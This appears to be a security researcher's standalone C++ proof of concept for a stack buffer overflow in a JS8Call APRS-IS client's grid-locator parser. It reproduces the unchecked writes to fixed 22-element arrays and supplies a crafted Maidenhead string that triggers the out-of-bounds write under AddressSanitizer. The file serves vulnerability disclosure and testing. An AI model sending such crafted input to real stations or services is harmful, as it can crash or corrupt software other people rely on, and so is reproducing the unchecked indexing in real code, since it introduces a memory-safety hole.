/**
 * poc_vul03.cpp — VUL-03 Stack Buffer Overflow PoC
 *
 * Vulnerability: APRSISClient::grid2deg() in JS8_Main/APRSISClient.cpp:161-212
 * writes to fixed-size stack arrays without bounds checking when processing
 * an extended Maidenhead grid locator string.
 *
 * This file reproduces the exact vulnerable logic using only C++17 stdlib
 * (no Qt dependency) so it can be compiled and run standalone.
 *
 * Build:
 *   g++ -std=c++17 -fsanitize=address,undefined -fno-omit-frame-pointer \
 *       -g poc_vul03.cpp -o poc_vul03
 *
 * Run:
 *   ./poc_vul03
 *
 * Expected output with ASAN:
 *   [SAFE]   AA00                 → OK (1 letter-pair match)
 *   [EXPLOIT] AA00AAAAAAAAAAAAAAAAAAAAAAAA → ASAN fires: stack-buffer-overflow
 */

#include <cmath>
#include <cstdio>
#include <regex>
#include <string>
#include <vector>

// ---------------------------------------------------------------------------
// Faithful reproduction of APRSISClient.cpp:121-136
//
// findall(re, content) → list of match groups
// Each entry is a vector of strings: [full_match, group1, group2, ...]
// ---------------------------------------------------------------------------
static std::vector<std::vector<std::string>> findall(const std::regex &re,
                                                     const std::string &content) {
    std::vector<std::vector<std::string>> all;
    auto begin = std::sregex_iterator(content.begin(), content.end(), re);
    auto end   = std::sregex_iterator();
    for (auto it = begin; it != end; ++it) {
        std::smatch m = *it;
        std::vector<std::string> groups;
        for (size_t i = 0; i < m.size(); ++i)
            groups.push_back(m[i].str());
        all.push_back(groups);
    }
    return all;
}

// ---------------------------------------------------------------------------
// Faithful reproduction of APRSISClient.cpp:161-212
//
// Converts an extended Maidenhead grid locator to (lat, lon) degrees.
// VULNERABLE: valx[22] and valy[22] are fixed-size stack arrays.
// The loops write valx[i*2] and valy[i*2] without checking i < 11.
// With 12+ letter-pair matches, index 22 is written → stack OOB write.
// ---------------------------------------------------------------------------
static std::pair<float, float> grid2deg(const std::string &locator) {
    std::string grid = locator;
    for (auto &c : grid) c = static_cast<char>(toupper(c));

    float lat = -90.0f;
    float lon = -90.0f;

    std::regex re_lats("([A-X])([A-X])");
    std::regex re_lons("(\\d)(\\d)");

    auto lats = findall(re_lats, grid);
    auto lons = findall(re_lons, grid);

    // -----------------------------------------------------------------------
    // VULNERABLE SECTION — verbatim from APRSISClient.cpp:170-196
    // Arrays are 22 elements (indices 0-21).  No bounds check on i.
    // -----------------------------------------------------------------------
    int valx[22];   // <-- fixed size, sourced directly from the original code
    int valy[22];

    int i = 0;
    int tot = 0;
    char A = 'A';

    for (auto &matched : lats) {
        char x = matched[1][0];
        char y = matched[2][0];

        // i=11 → valx[22] → ONE PAST END OF ARRAY → stack corruption
        valx[i * 2] = x - A;
        valy[i * 2] = y - A;

        i++;
        tot++;
    }

    i = 0;
    for (auto &matched : lons) {
        int x = matched[1][0] - '0';
        int y = matched[2][0] - '0';

        valx[i * 2 + 1] = x;
        valy[i * 2 + 1] = y;

        i++;
        tot++;
    }
    // -----------------------------------------------------------------------

    for (int j = 0; j < tot; j++) {
        int x = valx[j];
        int y = valy[j];

        int z = j - 1;
        // floordiv reproduced inline
        auto floordiv = [](long num, long den) -> long {
            if ((num ^ den) > 0) return num / den;
            ldiv_t r = ldiv(num, den);
            return r.rem ? r.quot - 1 : r.quot;
        };
        float scale = (float)(pow(10.0, floordiv(-(z - 1), 2)) *
                               pow(24.0, floordiv(-z, 2)));
        lon += scale * x;
        lat += scale * y;
    }

    lon *= 2.0f;
    return {lat, lon};
}

// ---------------------------------------------------------------------------
// Entry point
// ---------------------------------------------------------------------------
int main() {
    // --- Case 1: safe input (standard 4-char grid, 1 letter-pair match) ---
    {
        const std::string safe = "AA00";
        printf("[SAFE]    input=%-30s  letter-pair matches: 1  → ", safe.c_str());
        auto result = grid2deg(safe);
        printf("lat=%.4f lon=%.4f  OK\n", result.first, result.second);
    }

    // --- Case 2: malicious input (26-char grid, 12 letter-pair matches) ---
    //
    // Grid pattern (from Varicode.cpp:33):
    //   (?<grid>[A-X]{2}[0-9]{2}(?:[A-X]{2}(?:[0-9]{2})?)*)+
    //
    // "AA00AAAAAAAAAAAAAAAAAAAAAAAA" matches as:
    //   AA00  (standard 4-char base)
    //   + 11 x AA  (extended sub-squares, digits optional per spec)
    //
    // The regex ([A-X])([A-X]) then finds 12 non-overlapping letter-pairs:
    //   i=0  pos  0: AA → valx[0]   ← in bounds
    //   i=1  pos  4: AA → valx[2]   ← in bounds
    //   ...
    //   i=10 pos 22: AA → valx[20]  ← in bounds (last safe write)
    //   i=11 pos 24: AA → valx[22]  ← OUT OF BOUNDS  (array ends at [21])
    //                                  ASAN fires here
    {
        const std::string exploit = "AA00AAAAAAAAAAAAAAAAAAAAAAAA";
        printf("[EXPLOIT] input=%-30s  letter-pair matches: 12 → triggering...\n",
               exploit.c_str());

        // Count matches so the trigger is visible even without ASAN
        std::regex re_lats("([A-X])([A-X])");
        auto lats = findall(re_lats, exploit);
        printf("          findall([A-X][A-X]) returned %zu matches\n", lats.size());
        printf("          valx[i*2] last write index = %zu (array size = 22)\n",
               (lats.size() - 1) * 2);

        // This call overwrites valx[22] → stack-buffer-overflow
        auto result = grid2deg(exploit);

        // Only reached without ASAN / if stack not yet smashed
        printf("          lat=%.4f lon=%.4f  (stack already corrupted above)\n",
               result.first, result.second);
    }

    return 0;
}
